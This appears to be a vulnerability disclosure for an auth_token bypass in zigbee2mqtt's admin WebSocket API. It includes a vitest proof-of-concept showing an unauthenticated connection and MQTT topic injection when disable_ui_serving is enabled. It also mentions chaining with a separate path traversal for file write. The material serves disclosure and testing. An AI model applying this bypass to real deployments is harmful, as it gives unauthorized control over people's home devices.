# zigbee2mqtt — auth_token validation bypass, unauthenticated admin API access (CAN-2026-2045517)

**MITRE CAN:** CAN-2026-2045517
**Evidence date:** 2026-12-10 (mirror)  
**Status:** CVE ID requested via MITRE CNA-LR; this page is the durable evidence mirror.  
**Contact:** waterhunter2000@gmail.com

## Description (as submitted to MITRE)

zigbee2mqtt's frontend authentication middleware fails to validate the auth_token on administrative API paths: an unauthenticated caller can reach admin API endpoints (device and group control, settings) without presenting a valid token. Verified with a vitest PoC (poc_authbypass.test.ts) against the official code.

Combined with CAN-2026-2045587 (OTA hex.file_name path traversal) the same unauthenticated position yields arbitrary file write on the host. Vendor notified 2026-11-26 (Koenkk, same thread).

---

## PoC test

```typescript
// PoC: disable_ui_serving 跳过 auth_token —— 真实 socket、直接实例化 Frontend
import {afterEach, beforeEach, describe, expect, it, vi} from "vitest";
import * as data from "../mocks/data";
import WebSocket from "ws";
import * as wsNs from "ws";
import fs from "node:fs";
import {mockLogger} from "../mocks/logger";
import Frontend from "../../lib/extension/frontend";
import EventBus from "../../lib/eventBus";
import * as settings from "../../lib/util/settings";

const {mockLogger} = vi.hoisted(() => ({
    mockLogger: {
        log: vi.fn(), init: vi.fn(), info: vi.fn(), warning: vi.fn(),
        error: vi.fn(), debug: vi.fn(), cleanup: vi.fn(), logOutput: vi.fn(),
        add: vi.fn(), addTransport: vi.fn(), removeTransport: vi.fn(),
        setLevel: vi.fn(), getLevel: vi.fn(), setNamespacedLevels: vi.fn(),
        setDefaultsForNamespace: vi.fn(),
    },
}));

vi.mock("../../lib/util/logger", () => ({default: mockLogger}));

vi.mock("ws", async () => {
    const {createRequire} = await import("node:module");
    const req = createRequire(import.meta.url);
    const W: any = req("ws");
    return {default: W, Server: W.Server, WebSocket: W};
});

vi.mock("zigbee2mqtt-windfront", () => ({default: {getPath: (): string => "frontend-path"}}));
vi.mock("../../lib/util/staticFileServer", () => ({createStaticFileServer: vi.fn()}));

const TOKEN = "SUPERSECRET123";
const PORT = 18081;

const stubZigbee = {pro: vi.fn()} as any;
const stubMqtt = {onMessage: vi.fn(), retainedMessages: {}} as any;
const stubState = {} as any;

let fe: Frontend;
let eventBus: EventBus;

describe("PoC: disable_ui_serving auth bypass", () => {
    beforeEach(() => {
        data.writeDefaultConfiguration();
        data.writeDefaultState();
        settings.reRead();
    });
    afterEach(async () => { if (fe) { await fe.stop(); fe = undefined as any; } });

    it("control: 正常模式，无 token -> 4401 拒绝", async () => {
        settings.set(["frontend"], {enabled: true, port: PORT, host: "127.0.0.1", auth_token: TOKEN});
        eventBus = new EventBus();
        fe = new Frontend(stubZigbee, stubMqtt, stubState, vi.fn(), eventBus, vi.fn(), vi.fn(), vi.fn());
        await fe.start();

        const result = await new Promise<{opened: boolean; closeCode: number | undefined}>((resolve) => {
            const ws = new WebSocket(`ws://127.0.0.1:${PORT}/api`);
            ws.on("open", () => { /* upgrade 先成功，随后被 4401 关闭 */ });
            ws.on("close", (code) => resolve({opened: true, closeCode: code}));
            ws.on("error", () => resolve({opened: false, closeCode: undefined}));
        });
        expect(result.opened).toBe(true);      // upgrade 完成
        expect(result.closeCode).toBe(4401);   // 随即被 auth_token 校验关闭
    });

    it("bypass: disable_ui_serving=true -> 无 token 匿名连接成功，且注入任意 MQTT 主题", async () => {
        settings.set(["frontend"], {enabled: true, port: PORT, host: "127.0.0.1", auth_token: TOKEN, disable_ui_serving: true});
        eventBus = new EventBus();
        fe = new Frontend(stubZigbee, stubMqtt, stubState, vi.fn(), eventBus, vi.fn(), vi.fn(), vi.fn());
        await fe.start();

        const ws = new WebSocket(`ws://127.0.0.1:${PORT}/api`);   // 无 token
        await new Promise<void>((res, rej) => { ws.on("open", () => res()); ws.on("error", (e) => rej(e)); });
        await new Promise((r) => setTimeout(r, 500));
        ws.send(JSON.stringify({topic: "poc_authbypass", payload: {proof: true}}));
        await new Promise((r) => setTimeout(r, 1000));
        fs.writeFileSync("/tmp/poc_dbg2.txt", "onMsgCalls="+stubMqtt.onMessage.mock.calls.length
            +" args="+JSON.stringify(stubMqtt.onMessage.mock.calls.slice(0,2))
            +" logErr="+JSON.stringify(mockLogger.error.mock.calls.map(c=>String(c[0]).slice(0,80))));

        expect(stubMqtt.onMessage).toHaveBeenCalledWith("zigbee2mqtt/poc_authbypass", expect.any(Buffer));
        ws.close();
    });
});
```
